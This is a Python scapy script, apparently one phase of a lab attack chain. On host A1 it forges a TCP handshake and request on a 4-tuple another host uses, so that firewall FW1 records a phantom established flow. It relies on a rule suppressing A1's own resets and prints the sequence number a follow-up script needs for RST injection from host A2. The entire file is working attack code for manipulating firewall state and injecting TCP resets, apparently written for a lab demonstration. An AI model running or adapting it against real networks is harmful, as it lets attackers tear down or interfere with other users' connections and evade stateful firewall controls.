#!/usr/bin/env python3
# Phase 6, runs inside A1. A1 opens the connection on the same 4-tuple A2 used,
# driven by scapy so we know the exact sequence numbers. This one crosses A1 to R1
# to FW1 to R2 to Server, so FW1 records the flow as established. It assumes
# phantom-roles.sh already put the nft RST drop on A1, otherwise A1's kernel would
# reset the handshake. At the end it prints RST_SEQ, the server's rcv_nxt, which is
# the one number phase 7 needs. Run it with the /32 already toggled off so returns
# come back here.
#   python3 phase6_a1_scapy.py --sport 40000
import argparse, random, sys, time
from scapy.all import IP, TCP, sr1, send, conf
conf.verb = 0

def ts(): return time.strftime("%H:%M:%S")

ap = argparse.ArgumentParser()
ap.add_argument("--src",   default="10.1.1.10")
ap.add_argument("--sport", type=int, default=40000)
ap.add_argument("--dst",   default="10.1.0.10")
ap.add_argument("--dport", type=int, default=9000)
ap.add_argument("--payload", default="GET /account\n")
ap.add_argument("--hold", type=int, default=0,
                help="seconds to linger after printing the seq, handy for watching "
                     "by hand. Keep it under the server's idle or the server self "
                     "RSTs back through FW1 and clears the phantom. 0 just exits.")
a = ap.parse_args()

isn = random.randint(1, 0xFFFFFFFF - 100000)
ip = IP(src=a.src, dst=a.dst)

print(f"[{ts()}] SYN seq={isn}")
synack = sr1(ip/TCP(sport=a.sport, dport=a.dport, flags="S", seq=isn), timeout=5)
if not synack or not (synack.haslayer(TCP) and synack[TCP].flags & 0x12 == 0x12):
    print("No SYN-ACK. Check the /32 is toggled off, and that FW1 permits new from "
          "A1 and roles.sh ran.", file=sys.stderr)
    sys.exit(1)
srv_isn = synack[TCP].seq
my_seq, my_ack = isn + 1, srv_isn + 1
print(f"[{ts()}] SYN-ACK server_isn={srv_isn}, sending ACK")
send(ip/TCP(sport=a.sport, dport=a.dport, flags="A", seq=my_seq, ack=my_ack))

pl = a.payload.encode()
print(f"[{ts()}] PSH {len(pl)}B {a.payload!r}")
resp = sr1(ip/TCP(sport=a.sport, dport=a.dport, flags="PA", seq=my_seq, ack=my_ack)/pl,
           timeout=5)
my_seq += len(pl)
if resp and resp.haslayer(TCP):
    rlen = len(resp[TCP].payload)
    my_ack = resp[TCP].seq + rlen
    send(ip/TCP(sport=a.sport, dport=a.dport, flags="A", seq=my_seq, ack=my_ack))
    print(f"[{ts()}] server replied {rlen}B, ACKed")

rst_seq = my_seq
print(f"RST_SEQ={rst_seq}")
print("FW1 now holds this flow as ESTABLISHED. On A2, within the server idle "
      "window, run:")
print(f"  python3 phase7_a2_rst.py --sport {a.sport} --dport {a.dport} --seq {rst_seq}")
if a.hold > 0:
    print(f"[{ts()}] holding {a.hold}s, not sending FIN or RST")
    time.sleep(a.hold)
